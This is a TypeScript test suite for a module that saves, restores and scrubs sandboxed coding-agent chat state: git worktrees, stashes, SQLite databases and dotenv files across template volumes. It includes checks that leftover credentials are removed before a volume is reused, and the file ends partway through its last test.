// oxlint-disable effecttsgo/node-builtin-import -- these tests drive disposable Python, Git, SQLite and HTTP processes.
import * as NodeChildProcess from "node:child_process";
import * as NodeFSP from "node:fs/promises";
import * as NodePath from "node:path";

import { afterEach, describe, expect, it } from "vite-plus/test";

import {
  DERIVED_HOME_PATHS,
  adoptChatTemplate,
  restoreChat,
  saveChat,
  scrubChatRoot,
  sealChatTemplate,
} from "./guestChatState.ts";
import {
  artifactStore as makeArtifactStore,
  exists,
  git,
  localPort,
  sha256,
  statusLines,
  world as makeWorld,
  type Cleanups,
  type World,
} from "./guestTestFixture.ts";
import { prepareRemoteHost } from "./remotePreparation.ts";

const cleanups: Cleanups = [];
afterEach(async () => {
  for (const cleanup of cleanups.splice(0).toReversed()) await cleanup();
});
const world = () => makeWorld(cleanups);
const artifactStore = () => makeArtifactStore(cleanups);

function templateIdentity(w: World, key = "prepare-v1") {
  return {
    instanceId: w.instance(),
    mount: w.mount,
    root: w.root,
    repository: w.origin,
    key,
    runtimeSha256: w.runtimeSha256,
    maxAgeSeconds: 86_400,
  };
}

/** A sqlite database in WAL mode whose writer stays connected, like the guest T3 server. */
function openDatabaseWriter(path: string, rows: number) {
  const child = NodeChildProcess.spawn(
    "python3",
    [
      "-c",
      `import sqlite3,sys,time
db=sqlite3.connect(sys.argv[1]); db.execute('pragma journal_mode=wal'); db.execute('pragma wal_autocheckpoint=0')
db.execute('create table if not exists events(id integer primary key, body text)')
for i in range(${rows}): db.execute('insert into events(body) values (?)', ('event %d' % i,))
db.commit(); print('ready', flush=True); time.sleep(600)`,
      path,
    ],
    { stdio: ["ignore", "pipe", "inherit"] },
  );
  cleanups.push(() => void child.kill("SIGKILL"));
  return new Promise<() => void>((resolve) =>
    child.stdout.once("data", () => resolve(() => child.kill("SIGKILL"))),
  );
}

function sqlite(path: string, query: string) {
  return NodeChildProcess.execFileSync(
    "python3",
    [
      "-c",
      "import sqlite3,sys;print(sqlite3.connect(sys.argv[1]).execute(sys.argv[2]).fetchall())",
      path,
      query,
    ],
    { encoding: "utf8" },
  ).trim();
}

/** What an agent leaves behind in a turn, across every kind of state the chat owns. */
async function doChatWork(w: World) {
  const workspace = NodePath.join(w.root, "workspace");
  const home = NodePath.join(w.root, "home");
  await NodeFSP.writeFile(NodePath.join(workspace, "feature.txt"), "committed by the agent\n");
  git(workspace, "add", "feature.txt");
  git(workspace, "commit", "-qm", "agent commit");
  git(workspace, "update-ref", "refs/t3/checkpoints/thread-1/turn/1", "HEAD");
  await NodeFSP.writeFile(NodePath.join(workspace, "stashed-first.txt"), "first\n");
  git(workspace, "add", "stashed-first.txt");
  git(workspace, "stash", "push", "-q", "-m", "first stash");
  await NodeFSP.appendFile(NodePath.join(workspace, "README.md"), "stashed second\n");
  git(workspace, "stash", "push", "-q", "-m", "second stash");
  await NodeFSP.appendFile(NodePath.join(workspace, "staged.txt"), "staged\n");
  git(workspace, "add", "staged.txt");
  await NodeFSP.appendFile(NodePath.join(workspace, "README.md"), "unstaged\n");
  await NodeFSP.rm(NodePath.join(workspace, "remove-me.txt"));
  await NodeFSP.writeFile(NodePath.join(workspace, "untracked.txt"), "untracked\n");
  await NodeFSP.mkdir(NodePath.join(workspace, "notes"));
  await NodeFSP.symlink("../README.md", NodePath.join(workspace, "notes", "readme-link"));
  await NodeFSP.writeFile(NodePath.join(workspace, ".env.local"), "SECRET=agent\n", {
    mode: 0o600,
  });
  await NodeFSP.writeFile(NodePath.join(workspace, "huge.bin"), Buffer.alloc(11 * 1024 * 1024, 7));
  await NodeFSP.writeFile(NodePath.join(workspace, "node_modules", "chat-only.txt"), "derived\n");

  const thread = NodePath.join(home, ".t3", "worktrees", "repo", "thread-1");
  git(workspace, "worktree", "add", "-q", "-b", "t3/thread-1", thread);
  await NodeFSP.writeFile(NodePath.join(thread, "thread.txt"), "thread work\n");
  git(thread, "add", "thread.txt");
  await NodeFSP.appendFile(NodePath.join(thread, "README.md"), "thread unstaged\n");
  await NodeFSP.writeFile(NodePath.join(thread, "thread-untracked.txt"), "thread untracked\n");

  const transcripts = NodePath.join(home, ".claude", "projects", "-root-workspace");
  await NodeFSP.mkdir(transcripts, { recursive: true });
  await NodeFSP.writeFile(NodePath.join(transcripts, "session.jsonl"), '{"turn":1}\n{"turn":2}\n');
  await NodeFSP.mkdir(NodePath.join(home, ".codex", "sessions"), { recursive: true });
  await NodeFSP.writeFile(
    NodePath.join(home, ".codex", "sessions", "rollout.jsonl"),
    '{"codex":1}\n',
  );
  await NodeFSP.writeFile(NodePath.join(home, ".npm", "chat-cache"), "derived\n");
  const stopWriter = await openDatabaseWriter(
    NodePath.join(home, ".t3", "userdata", "state.sqlite"),
    25,
  );
  // An uncheckpointed WAL left by a writer that died without closing, as a killed server leaves it.
  stopWriter();
}

const DURABLE_SKIP = [...DERIVED_HOME_PATHS, ".t3/worktrees"];

/**
 * Git records a working-tree file's executable bit and nothing else of its
 * mode, so tree files compare on that bit; home files keep their full mode.
 */
async function hashTree(base: string, entries: ReadonlyArray<string>, modeMask: number) {
  const result: Record<string, string> = {};
  for (const rel of entries) {
    const path = NodePath.join(base, rel);
    const stat = await NodeFSP.lstat(path);
    if (stat.isSymbolicLink()) result[rel] = `link:${await NodeFSP.readlink(path)}`;
    else if (stat.isFile())
      result[rel] = `${(stat.mode & modeMask).toString(8)}:${sha256(await NodeFSP.readFile(path))}`;
  }
  return result;
}

async function walkFiles(base: string, skip: ReadonlyArray<string>, rel = ""): Promise<string[]> {
  const found: string[] = [];
  for (const entry of await NodeFSP.readdir(NodePath.join(base, rel), { withFileTypes: true })) {
    const child = rel ? `${rel}/${entry.name}` : entry.name;
    if (skip.some((path) => child === path || child.startsWith(`${path}/`))) continue;
    if (entry.isDirectory()) found.push(...(await walkFiles(base, skip, child)));
    else found.push(child);
  }
  return found;
}

/** Every piece of chat state a resume must reproduce, as content hashes and git's own views. */
async function chatState(root: string) {
  const workspace = NodePath.join(root, "workspace");
  const trees = git(workspace, "worktree", "list", "--porcelain")
    .split("\n")
    .filter((line) => line.startsWith("worktree "))
    .map((line) => line.slice("worktree ".length));
  const perTree: Record<string, unknown> = {};
  for (const tree of trees) {
    const listed = git(tree, "ls-files", "-co", "--exclude-standard", "-z").split("\0");
    const ignored = git(tree, "ls-files", "-o", "-i", "--exclude-standard", "--directory", "-z")
      .split("\0")
      .filter((rel) => rel && !rel.endsWith("/"));
    const present: string[] = [];
    for (const rel of [...listed, ...ignored].filter(Boolean))
      if ((await NodeFSP.lstat(NodePath.join(tree, rel)).catch(() => null)) !== null) {
        const size = (await NodeFSP.lstat(NodePath.join(tree, rel))).size;
        if (size <= 10 * 1024 * 1024) present.push(rel);
      }
    perTree[NodePath.relative(root, tree)] = {
      head:
        git(tree, "rev-parse", "--symbolic-full-name", "HEAD") || git(tree, "rev-parse", "HEAD"),
      status: statusLines(tree),
      index: git(tree, "ls-files", "-s"),
      files: await hashTree(tree, [...new Set(present)].sort(), 0o100),
    };
  }
  const home = NodePath.join(root, "home");
  const journal = JSON.parse(
    await NodeFSP.readFile(NodePath.join(root, "preparation.json"), "utf8"),
  );
  return {
    refs: git(workspace, "for-each-ref", "--format=%(refname) %(objectname)"),
    stash: git(workspace, "stash", "list", "--format=%H %gs"),
    trees: perTree,
    home: await hashTree(home, (await walkFiles(home, DURABLE_SKIP)).sort(), 0o777),
    brokerToken: sha256(await NodeFSP.readFile(NodePath.join(root, "broker-token"))),
    journal: {
      intent: journal.intent,
      environmentId: journal.environmentId,
      installed: journal.installedFiles,
    },
  };
}

/**
 * A filler seals the volume's template at c1 and commits it; a new chat then
 * starts on that template at c2, does a turn's work, and saves.
 */
async function savedChat(w: World, store: Awaited<ReturnType<typeof artifactStore>>) {
  const c1 = w.head();
  await w.newMac("empty");
  expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
  const filler = await w.prepareInput("filler-chat", c1);
  await prepareRemoteHost(localPort, filler);
  await sealChatTemplate(localPort, { ...templateIdentity(w), files: filler.files });
  await saveChat(localPort, {
    root: w.root,
    mode: "final",
    uploadUrl: store.url("filler"),
    maxBytes: 64 * 1024 * 1024,
    previousFingerprint: null,
  });
  await scrubChatRoot(localPort, { mount: w.mount, root: w.root });
  await w.depart("commit");

  const c2 = await w.advance("c2");
  await w.newMac();
  expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("hit");
  const chat = await w.prepareInput("chat-1", c2);
  const ready = await prepareRemoteHost(localPort, chat);
  await doChatWork(w);
  const expected = await chatState(w.root);
  const saved = await saveChat(localPort, {
    root: w.root,
    mode: "final",
    uploadUrl: store.url("chat-1/1"),
    maxBytes: 64 * 1024 * 1024,
    previousFingerprint: null,
  });
  if (saved.kind !== "saved") throw new Error("expected a saved snapshot");
  await w.depart("abandon");
  return { c1, c2, chat, environmentId: ready.environmentId, expected, saved };
}

const workspaceStatus = [
  " D remove-me.txt",
  " M README.md",
  "?? notes/readme-link",
  "?? untracked.txt",
  "M  staged.txt",
];

describe("guest chat state", () => {
  it("restores a released chat byte for byte onto a template at another revision, then prepares it in place", async () => {
    const w = await world();
    const store = await artifactStore();
    const { c1, chat, environmentId, expected, saved } = await savedChat(w, store);

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("hit");
    expect(
      (
        await NodeFSP.readFile(
          NodePath.join(w.root, "workspace.partial", "node_modules", ".installed-at"),
          "utf8",
        )
      ).trim(),
      "the adopted template is a checkout of the earlier revision",
    ).toBe(c1);
    await restoreChat(localPort, {
      root: w.root,
      snapshot: { url: store.url("chat-1/1"), sha256: saved.sha256 },
    });

    expect(await chatState(w.root)).toEqual(expected);
    const workspace = NodePath.join(w.root, "workspace");
    expect(statusLines(workspace)).toEqual(workspaceStatus);
    expect(git(workspace, "stash", "list", "--format=%gs")).toBe(
      "On main: second stash\nOn main: first stash",
    );
    expect(git(workspace, "stash", "show", "--name-only", "stash@{1}")).toBe("stashed-first.txt");
    expect(git(workspace, "for-each-ref", "--format=%(refname)", "refs/t3")).toBe(
      "refs/t3/checkpoints/thread-1/turn/1",
    );
    expect(await NodeFSP.readFile(NodePath.join(workspace, ".env.local"), "utf8")).toBe(
      "SECRET=agent\n",
    );
    expect(
      sqlite(
        NodePath.join(w.root, "home/.t3/userdata/state.sqlite"),
        "select count(*) from events",
      ),
    ).toBe("[(25,)]");
    expect(
      await NodeFSP.readFile(NodePath.join(w.root, "home/.t3/userdata/environment-id"), "utf8"),
    ).toBe(`${environmentId}\n`);

    expect(
      await exists(NodePath.join(workspace, "huge.bin")),
      "ignored files over 10 MiB are derived",
    ).toBe(false);
    expect(
      await exists(NodePath.join(workspace, "node_modules", "chat-only.txt")),
      "node_modules is derived",
    ).toBe(false);
    expect(
      (
        await NodeFSP.readFile(NodePath.join(workspace, "node_modules", ".installed-at"), "utf8")
      ).trim(),
      "dependencies are the template's until preparation updates them",
    ).toBe(c1);
    expect(
      await exists(NodePath.join(w.root, "home/.npm/chat-cache")),
      "home caches are derived",
    ).toBe(false);
    expect(await NodeFSP.readFile(NodePath.join(w.root, "home/.npm/prepared"), "utf8")).toBe(
      "cache\n",
    );

    const reopened = await prepareRemoteHost(localPort, chat);
    expect(reopened.environmentId).toBe(environmentId);
    expect(statusLines(workspace)).toEqual(workspaceStatus);
  });

  it("restores a released chat onto an empty volume after a cache miss", async () => {
    const w = await world();
    const store = await artifactStore();
    const { chat, environmentId, expected, saved } = await savedChat(w, store);

    await w.newMac("empty");
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    await restoreChat(localPort, {
      root: w.root,
      snapshot: { url: store.url("chat-1/1"), sha256: saved.sha256 },
    });

    expect(await chatState(w.root)).toEqual(expected);
    expect(await exists(NodePath.join(w.root, "workspace", "node_modules"))).toBe(false);
    expect(await exists(NodePath.join(w.root, "home/.npm"))).toBe(false);
    expect(await exists(NodePath.join(w.root, "runtime"))).toBe(false);

    const reopened = await prepareRemoteHost(localPort, chat);
    expect(reopened.environmentId).toBe(environmentId);
    expect(statusLines(NodePath.join(w.root, "workspace"))).toEqual(workspaceStatus);
  });

  it("reopens a chat whose branch moved past the revision it was created at", async () => {
    const w = await world();
    const store = await artifactStore();
    const c1 = w.head();
    await w.newMac("empty");
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    const chat = await w.prepareInput("chat-1", c1);
    const ready = await prepareRemoteHost(localPort, chat);
    // The agent pulls what landed on main since the chat began.
    const c2 = await w.advance("c2");
    const workspace = NodePath.join(w.root, "workspace");
    git(workspace, "fetch", "-q", "origin", "main");
    git(workspace, "merge", "-q", "--ff-only", "FETCH_HEAD");
    const saved = await saveChat(localPort, {
      root: w.root,
      mode: "final",
      uploadUrl: store.url("chat-1/1"),
      maxBytes: 64 * 1024 * 1024,
      previousFingerprint: null,
    });
    if (saved.kind !== "saved") throw new Error("expected a saved snapshot");
    await w.depart("abandon");

    await w.newMac("empty");
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    await restoreChat(localPort, {
      root: w.root,
      snapshot: { url: store.url("chat-1/1"), sha256: saved.sha256 },
    });
    const reopened = await prepareRemoteHost(localPort, chat);
    expect([reopened.environmentId, git(workspace, "rev-parse", "HEAD")]).toEqual([
      ready.environmentId,
      c2,
    ]);
  });

  it("keeps saving and restoring a chat across Macs whose shallow histories differ", async () => {
    const w = await world();
    const store = await artifactStore();
    let generation = 0;
    const save = async () => {
      const key = `chat-1/${++generation}`;
      const saved = await saveChat(localPort, {
        root: w.root,
        mode: "final",
        uploadUrl: store.url(key),
        maxBytes: 64 * 1024 * 1024,
        previousFingerprint: null,
      });
      if (saved.kind !== "saved") throw new Error("expected a saved snapshot");
      await w.depart("abandon");
      return { url: store.url(key), sha256: saved.sha256 };
    };
    const reopen = async (snapshot: { url: string; sha256: string }) => {
      await w.newMac("empty");
      expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
      await restoreChat(localPort, { root: w.root, snapshot });
      await prepareRemoteHost(localPort, chat);
    };
    // The chat begins at a revision with history behind it, which its shallow clone leaves out.
    const pinned = await w.advance("pinned");
    await w.newMac("empty");
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    const chat = await w.prepareInput("chat-1", pinned);
    await prepareRemoteHost(localPort, chat);
    const workspace = NodePath.join(w.root, "workspace");
    await NodeFSP.writeFile(NodePath.join(workspace, "agent.txt"), "turn 1\n");
    git(workspace, "add", "agent.txt");
    git(workspace, "commit", "-qm", "agent turn 1");
    // Main moves on, and the chat's refresh brings it in.
    await w.advance("later");
    git(workspace, "fetch", "-q", "origin", "main:refs/remotes/origin/main");
    await reopen(await save());
    await reopen(await save());
    // As a Mac restored before this fix stands: the commit whose parent it never fetched unmarked.
    const shallow = NodePath.join(workspace, ".git", "shallow");
    const marked = (await NodeFSP.readFile(shallow, "utf8")).split("\n");
    expect(marked, "a restore marks where its history stops").toContain(pinned);
    await NodeFSP.writeFile(shallow, marked.filter((commit) => commit !== pinned).join("\n"));

    await NodeFSP.writeFile(NodePath.join(workspace, "agent.txt"), "turn 2\n");
    git(workspace, "commit", "-qam", "agent turn 2");
    const expected = await chatState(w.root);
    await reopen(await save());
    expect(await chatState(w.root)).toEqual(expected);
    expect(git(workspace, "log", "--format=%s", "-3")).toBe("agent turn 2\nagent turn 1\npinned");
  });

  it("converges when a restore is rerun after stopping at any point", async () => {
    const w = await world();
    const store = await artifactStore();
    const { expected, saved } = await savedChat(w, store);
    const snapshot = { url: store.url("chat-1/1"), sha256: saved.sha256 };

    await w.newMac();
    await adoptChatTemplate(localPort, templateIdentity(w));
    await expect(
      restoreChat(localPort, { root: w.root, snapshot: { ...snapshot, url: store.url("filler") } }),
    ).rejects.toThrow("Snapshot digest mismatch");
    await restoreChat(localPort, { root: w.root, snapshot });
    expect(await chatState(w.root)).toEqual(expected);

    await restoreChat(localPort, { root: w.root, snapshot });
    expect(await chatState(w.root), "a finished restore is not redone").toEqual(expected);

    const receipt = NodePath.join(w.root, "restore.json");
    await NodeFSP.writeFile(receipt, JSON.stringify({ sha256: saved.sha256, done: false }));
    await restoreChat(localPort, { root: w.root, snapshot });
    expect(await chatState(w.root), "stopped after writing the journal").toEqual(expected);

    await NodeFSP.writeFile(receipt, JSON.stringify({ sha256: saved.sha256, done: false }));
    await NodeFSP.rm(NodePath.join(w.root, "preparation.json"));
    await restoreChat(localPort, { root: w.root, snapshot });
    expect(await chatState(w.root), "stopped after laying down the workspace and home").toEqual(
      expected,
    );

    await expect(
      restoreChat(localPort, { root: w.root, snapshot: { ...snapshot, sha256: "0".repeat(64) } }),
    ).rejects.toThrow("This root holds a different restore");
  });

  it("saves a consistent database under a live writer, and skips a root that has not changed", async () => {
    const w = await world();
    const store = await artifactStore();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    const chat = await w.prepareInput("chat-live", w.head());
    await prepareRemoteHost(localPort, chat);
    await openDatabaseWriter(NodePath.join(w.root, "home/.t3/userdata/state.sqlite"), 40);
    const save = (key: string, previousFingerprint: string | null) =>
      saveChat(localPort, {
        root: w.root,
        mode: "live",
        uploadUrl: store.url(key),
        maxBytes: 64 * 1024 * 1024,
        previousFingerprint,
      });

    const first = await save("live/1", null);
    if (first.kind !== "saved") throw new Error("expected a saved snapshot");
    expect(await save("live/2", first.fingerprint)).toEqual({
      kind: "unchanged",
      fingerprint: first.fingerprint,
    });
    expect(store.object("live/2"), "an unchanged root uploads nothing").toBeUndefined();
    await NodeFSP.writeFile(NodePath.join(w.root, "workspace", "later.txt"), "later\n");
    const second = await save("live/3", first.fingerprint);
    expect(second.kind).toBe("saved");
    if (second.kind !== "saved") throw new Error("expected a saved snapshot");

    await w.depart("abandon");
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    await restoreChat(localPort, {
      root: w.root,
      snapshot: { url: store.url("live/3"), sha256: second.sha256 },
    });
    const database = NodePath.join(w.root, "home/.t3/userdata/state.sqlite");
    expect(await exists(`${database}-wal`), "a live save copies the database, not its WAL").toBe(
      false,
    );
    expect(sqlite(database, "pragma integrity_check")).toBe("[('ok',)]");
    expect(sqlite(database, "select count(*) from events")).toBe("[(40,)]");
    expect(await NodeFSP.readFile(NodePath.join(w.root, "workspace", "later.txt"), "utf8")).toBe(
      "later\n",
    );
    expect(
      git(NodePath.join(w.root, "workspace"), "rev-parse", "--abbrev-ref", "HEAD"),
      "a branch with no commits of its own still comes back",
    ).toBe("main");
  });

  it("saves worktrees and clones an agent made anywhere in the home through git, without their installs", async () => {
    const w = await world();
    const store = await artifactStore();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    await prepareRemoteHost(localPort, await w.prepareInput("chat-stray", w.head()));
    const workspace = NodePath.join(w.root, "workspace");
    const home = NodePath.join(w.root, "home");
    const install = Buffer.alloc(16 * 1024 * 1024, 1);

    const stray = NodePath.join(home, "fuzz", "wt-fix3");
    git(workspace, "worktree", "add", "-q", "-b", "fix3", stray);
    await NodeFSP.writeFile(NodePath.join(stray, "fix.txt"), "staged fix\n");
    git(stray, "add", "fix.txt");
    await NodeFSP.appendFile(NodePath.join(stray, "README.md"), "unstaged\n");
    await NodeFSP.writeFile(NodePath.join(stray, "notes.txt"), "untracked\n");
    await NodeFSP.writeFile(NodePath.join(stray, ".env.local"), "SECRET=fix3\n");
    await NodeFSP.mkdir(NodePath.join(stray, "node_modules", "dep"), { recursive: true });
    await NodeFSP.writeFile(NodePath.join(stray, "node_modules", "dep", "index.js"), install);

    const clone = NodePath.join(home, "src", "tool");
    git(w.base, "clone", "-q", w.origin, clone);
    await NodeFSP.appendFile(NodePath.join(clone, "staged.txt"), "clone staged\n");
    git(clone, "add", "staged.txt");
    await NodeFSP.writeFile(NodePath.join(clone, "draft.txt"), "clone untracked\n");
    await NodeFSP.writeFile(NodePath.join(clone, ".env"), "SECRET=clone\n");
    await NodeFSP.writeFile(NodePath.join(clone, "build.bin"), install);
    await NodeFSP.mkdir(NodePath.join(clone, "node_modules"));
    await NodeFSP.writeFile(NodePath.join(clone, "node_modules", "dep.js"), install);

    const saved = await saveChat(localPort, {
      root: w.root,
      mode: "final",
      uploadUrl: store.url("stray/1"),
      maxBytes: 8 * 1024 * 1024,
      previousFingerprint: null,
    });
    if (saved.kind !== "saved") throw new Error("expected a saved snapshot");

    await w.depart("abandon");
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    await restoreChat(localPort, {
      root: w.root,
      snapshot: { url: store.url("stray/1"), sha256: saved.sha256 },
    });

    expect(git(stray, "rev-parse", "--abbrev-ref", "HEAD")).toBe("fix3");
    expect(statusLines(stray)).toEqual([" M README.md", "?? notes.txt", "A  fix.txt"]);
    expect(await NodeFSP.readFile(NodePath.join(stray, ".env.local"), "utf8")).toBe(
      "SECRET=fix3\n",
    );
    expect(await exists(NodePath.join(stray, "node_modules")), "its install is derived").toBe(
      false,
    );
    expect(statusLines(clone)).toEqual(["?? draft.txt", "M  staged.txt"]);
    expect(await NodeFSP.readFile(NodePath.join(clone, ".env"), "utf8")).toBe("SECRET=clone\n");
    expect(
      [
        await exists(NodePath.join(clone, "node_modules")),
        await exists(NodePath.join(clone, "build.bin")),
      ],
      "a clone's ignored directories and large ignored files are derived",
    ).toEqual([false, false]);
  });

  it("names the largest saved paths when a save cannot fit, and drops the note once one does", async () => {
    const w = await world();
    const store = await artifactStore();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    await prepareRemoteHost(localPort, await w.prepareInput("chat-full", w.head()));
    const home = NodePath.join(w.root, "home");
    const capture = NodePath.join(home, "data", "runs", "capture.raw");
    await NodeFSP.mkdir(NodePath.dirname(capture), { recursive: true });
    await NodeFSP.writeFile(capture, Buffer.alloc(12 * 1024 * 1024, 2));
    const save = (key: string) =>
      saveChat(localPort, {
        root: w.root,
        mode: "live",
        uploadUrl: store.url(key),
        maxBytes: 8 * 1024 * 1024,
        previousFingerprint: null,
      });
    const note = NodePath.join(home, ".t3", "save-failure.json");

    await expect(save("full/1")).rejects.toThrow("The chat snapshot exceeds 8388608 bytes");
    const failure = JSON.parse(await NodeFSP.readFile(note, "utf8"));
    expect([failure.limit, failure.largest[0]]).toEqual([
      8 * 1024 * 1024,
      { path: NodePath.join(home, "data", "runs", "capture.raw"), bytes: 12 * 1024 * 1024 },
    ]);

    await NodeFSP.rm(capture);
    expect((await save("full/2")).kind).toBe("saved");
    expect(await exists(note)).toBe(false);
  });

  it("keeps every chat's state out of the shared template and never adopts an unsealed volume", async () => {
    const w = await world();
    const store = await artifactStore();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
    const filler = await w.prepareInput("filler-chat", w.head());
    await prepareRemoteHost(localPort, filler);
    const digest = await sealChatTemplate(localPort, {
      ...templateIdentity(w),
      files: filler.files,
    });
    const marker = await NodeFSP.readFile(NodePath.join(w.mount, "template.json"), "utf8");
    expect(
      await sealChatTemplate(localPort, { ...templateIdentity(w), files: filler.files }),
      "a rerun reports the same sealed template",
    ).toBe(digest);
    expect(
      await NodeFSP.readFile(NodePath.join(w.mount, "template.json"), "utf8"),
      "a second seal is a no-op",
    ).toBe(marker);

    const template = NodePath.join(w.mount, "template");
    expect((await NodeFSP.readdir(template)).sort()).toEqual([
      "artifact",
      "home",
      "warm.json",
      "workspace.partial",
    ]);
    expect((await walkFiles(NodePath.join(template, "home"), [])).sort()).toEqual([
      ".local/bin/tool",
      ".npm/prepared",
    ]);
    const partial = NodePath.join(template, "workspace.partial");
    expect(git(partial, "for-each-ref", "--format=%(refname)")).toBe("refs/remotes/origin/main");
    expect(git(partial, "rev-parse", "--abbrev-ref", "HEAD"), "HEAD is detached").toBe("HEAD");

    await saveChat(localPort, {
      root: w.root,
      mode: "final",
      uploadUrl: store.url("filler"),
      maxBytes: 64 * 1024 * 1024,
      previousFingerprint: null,
    });
    // Go writes its module cache read-only, so nothing inside can be unlinked as is.
    const modules = NodePath.join(w.root, "home", "go", "pkg", "mod", "example.com@v1");
    await NodeFSP.mkdir(modules, { recursive: true });
    await NodeFSP.writeFile(NodePath.join(modules, "go.mod"), "module example.com\n");
    await NodeFSP.chmod(modules, 0o555);
    await NodeFSP.chmod(NodePath.dirname(modules), 0o555);
    await NodeFSP.writeFile(
      NodePath.join(w.mount, "stash.txt"),
      "a chat's data left on the volume\n",
    );
    // An immutable file survives a plain rmtree, and macOS's trash folders sit outside the digest.
    const pinned = NodePath.join(w.mount, "pinned.txt");
    await NodeFSP.writeFile(pinned, "a chat's data the chat made immutable\n");
    try {
      NodeChildProcess.execFileSync("chflags", ["uchg", pinned]);
    } catch {
      // No chflags on this platform: the file is merely left over, which scrub removes too.
    }
    await NodeFSP.mkdir(NodePath.join(w.mount, ".Trashes", "501"), { recursive: true });
    await NodeFSP.writeFile(NodePath.join(w.mount, ".Trashes", "501", "trashed.txt"), "data\n");
    await scrubChatRoot(localPort, { mount: w.mount, root: w.root, templateDigest: digest });
    await scrubChatRoot(localPort, { mount: w.mount, root: w.root, templateDigest: digest });
    expect(
      (await NodeFSP.readdir(w.mount)).sort(),
      "only the sealed template is committed",
    ).toEqual(["cache.lock", "template", "template.json"]);
    await expect(
      saveChat(localPort, {
        root: w.root,
        mode: "final",
        uploadUrl: store.url("never"),
        maxBytes: 64 * 1024 * 1024,
        previousFingerprint: null,
      }),
    ).rejects.toThrow("No prepared chat lives at this root");
    await w.depart("commit");

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("hit");
    expect(
      await adoptChatTemplate(localPort, templateIdentity(w)),
      "a rerun returns its receipt",
    ).toBe("hit");
    expect(
      await exists(NodePath.join(w.mount, "template.json")),
      "adoption removes the marker first",
    ).toBe(false);
    const reader = await w.prepareInput("reader-chat", w.head());
    await prepareRemoteHost(localPort, reader);
    await NodeFSP.writeFile(NodePath.join(w.root, "workspace", ".env.local"), "SECRET=reader\n");
    await NodeFSP.mkdir(NodePath.join(w.root, "workspace", "service"));
    await NodeFSP.writeFile(
      NodePath.join(w.root, "workspace", "service", ".env"),
      "TOKEN=reader\n",
    );
    // A reader whose halt was skipped: its volume, chat root and all, becomes the next parent.
    await w.depart("commit");

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    expect(await NodeFSP.readdir(w.root), "the poisoned chat root is never handed out").toEqual([
      "adopt.json",
    ]);
    // The rest of a leftover root is deleted in the background, so this checks whatever is left.
    for (const entry of await NodeFSP.readdir(w.mount))
      if (entry.startsWith("trash-"))
        expect(
          [
            await exists(NodePath.join(w.mount, entry, "home", ".claude", ".credentials.json")),
            await exists(NodePath.join(w.mount, entry, "workspace", ".env.local")),
            await exists(NodePath.join(w.mount, entry, "workspace", "service", ".env")),
            await exists(NodePath.join(w.mount, entry, "broker-token")),
          ],
          "a leftover chat's credentials and dotenv files are gone before adoption returns",
        ).toEqual([false, false, false, false]);
  });

  it("clears a builder's half-sealed copy and anything else unknown from the volume before adopting", async () => {
    const w = await world();
    await w.newMac();
    // A builder that died between cloning its root and scrubbing the clone, then committed.
    const partial = NodePath.join(w.mount, "template.partial");
    await NodeFSP.mkdir(NodePath.join(partial, "home", ".codex"), { recursive: true });
    await NodeFSP.writeFile(NodePath.join(partial, "home", ".codex", "auth.json"), "{}\n");
    await NodeFSP.writeFile(NodePath.join(partial, "broker-token"), "token\n");
    await NodeFSP.mkdir(NodePath.join(w.mount, "stray", "deep"), { recursive: true });
    await NodeFSP.writeFile(NodePath.join(w.mount, "stray", "deep", "secret"), "secret\n");
    await w.depart("commit");

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    const left = NodeChildProcess.execFileSync("find", [w.mount], { encoding: "utf8" });
    expect(
      left.split("\n").filter((path) => /auth\.json$|broker-token$|secret$|stray/.test(path)),
      "nothing of another Mac's credentials outlives adoption",
    ).toEqual([]);
  });

  it("empties the volume's trash folders and leaves an inherited bin unreadable on adopt", async () => {
    const w = await world();
    await w.newMac();
    for (const bin of [".Trashes/501", "trash-stash"]) {
      await NodeFSP.mkdir(NodePath.join(w.mount, bin), { recursive: true });
      await NodeFSP.writeFile(NodePath.join(w.mount, bin, "auth.json"), "{}\n");
    }
    await w.depart("commit");

    await w.newMac();
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    for (const path of [".Trashes/501/auth.json", "trash-stash/auth.json"])
      await expect(
        NodeFSP.readFile(NodePath.join(w.mount, path), "utf8"),
        `${path} is gone or unreadable once adopt returns`,
      ).rejects.toThrow();
    // The bin is deleted by root on a Mac; here the background delete may still be running.
    for (const entry of await NodeFSP.readdir(w.mount))
      if (entry.startsWith("trash-"))
        await NodeFSP.chmod(NodePath.join(w.mount, entry), 0o700).catch(() => undefined);
  });

  it("opens a chat even when macOS recreates its system folders while adopt clears them", async () => {
    const w = await world();
    await w.newMac();
    // macOS writes these on its own schedule; a loop stands in for it.
    const recreate = NodeChildProcess.spawn(
      "sh",
      ["-c", 'while :; do mkdir -p "$1/.TemporaryItems/folders"; done', "sh", w.mount],
      { stdio: "ignore", detached: true },
    );
    // The whole group, so no mkdir outlives the loop and races the world's cleanup.
    const stop = async () => {
      if (recreate.exitCode !== null || recreate.signalCode !== null) return;
      const exited = new Promise((resolve) => recreate.once("exit", resolve));
      process.kill(-recreate.pid!, "SIGKILL");
      await exited;
    };
    cleanups.push(stop);
    expect(await adoptChatTemplate(localPort, templateIdentity(w))).toBe("miss");
    await stop();
  });

  it("refuses to commit a template its chat changed after it was sealed", async () => {
    const w = await world();
    await w.newMac("empty");
    await adoptChatTemplate(localPort, templateIdentity(w));
